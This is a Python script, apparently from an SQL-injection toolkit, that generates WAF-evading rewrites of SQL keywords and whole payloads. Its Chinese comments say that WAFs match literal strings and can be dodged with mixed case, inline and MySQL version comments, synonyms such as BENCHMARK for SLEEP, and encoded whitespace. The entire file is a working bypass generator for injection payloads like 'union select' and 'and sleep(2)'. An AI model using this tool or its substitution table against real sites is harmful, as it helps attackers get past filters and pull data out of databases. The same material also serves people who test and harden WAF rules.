#!/usr/bin/env python3
# -*- coding: utf-8 -*-
import os, sys
sys.path.insert(0, os.path.dirname(os.path.dirname(os.path.abspath(__file__))))
from sqli_common import *
"""
关键字变形 —— WAF 认的是字面，改写法就能绕过一半
------------------------------------------------------------------
WAF 的规则本质是字符串匹配：拦 "union select" 这个连续片段。
只要不出现这个片段、但数据库仍然理解，就绕过去了。
四个方向：换大小写、插注释、换同义词、用版本注释包裹。
"""
import argparse

SAME = {
    "union":    ["UNION", "UnIoN", "/*!50000UNION*/", "union%0a"],
    "select":   ["SELECT", "SeLeCt", "/*!50000SELECT*/", "select%09"],
    "from":     ["FROM", "FrOm", "/*!50000FROM*/"],
    "where":    ["WHERE", "WhErE", "/*!50000WHERE*/"],
    "and":      ["AND", "&&", "aNd"],
    "or":       ["OR", "||", "oR"],
    "sleep":    ["SLEEP", "sleep", "BENCHMARK", "pg_sleep"],
    "substr":   ["SUBSTR", "SUBSTRING", "MID", "substr"],
    "ascii":    ["ASCII", "ORD", "ascii"],
    "concat":   ["CONCAT", "CONCAT_WS", "concat"],
    "group_concat": ["GROUP_CONCAT", "group_concat", "STRING_AGG"],
    "information_schema": ["INFORMATION_SCHEMA", "information_schema",
                           "/*!50000information_schema*/", "Information_Schema"],
    "=":        ["=", " LIKE ", " REGEXP ", " IN ", " <=> "],
    " ":        ["/**/", "%09", "%0a", "%0d", "+", "(%20)"],
}

def variants(kw):
    k = kw.strip().lower()
    out = []
    if k in SAME:
        out = list(SAME[k])
    # 通用：大小写交替 + 中间插注释
    alt = "".join(c.upper() if i % 2 else c.lower() for i, c in enumerate(kw))
    out.append(alt)
    out.append("/**/".join(kw))
    out.append(kw.upper())
    seen, uniq = set(), []
    for v in out:
        if v not in seen and v != kw:
            seen.add(v)
            uniq.append(v)
    return uniq

def main():
    ap = argparse.ArgumentParser(
        description="关键字变形：给一个关键字或整段 payload，生成 WAF 眼里的不同写法。",
        epilog="例：python 06_bypass/keyword_mutate.py --kw \"union select\" ；或 --kw \"and sleep(2)\" 整段变形")
    ap.add_argument("--kw", default="select", help="要变形的内容，默认 select")
    ap.add_argument("--all", action="store_true", help="不是逐个关键词变形，而是把整段按词拆开组合（数量会爆炸，慎用）")
    ap.add_argument("--json", action="store_true", help="输出 JSON")
    a = ap.parse_args()

    words = a.kw.split()
    if a.all:
        import itertools
        pools = []
        for w in words:
            vs = [w] + variants(w)
            pools.append(vs)
        combos = []
        for c in itertools.product(*pools):
            combos.append(" ".join(c))
            if len(combos) >= 200:
                break
        if a.json:
            json_out({"input": a.kw, "count": len(combos), "variants": combos})
            return
        ok("组合出 %d 种写法（截断到 200）" % len(combos))
        print()
        for c in combos[:60]:
            print("    " + c)
        if len(combos) > 60:
            info("……还有 %d 条，用 --json 导出全部" % (len(combos) - 60))
        return

    if a.json:
        json_out({"input": a.kw, "words": {w: variants(w) for w in words}})
        return
    for w in words:
        vs = variants(w)
        print()
        print("  %s %s%s" % (BOLD, w, RESET))
        for v in vs:
            print("      " + v)

if __name__ == "__main__":
    main()
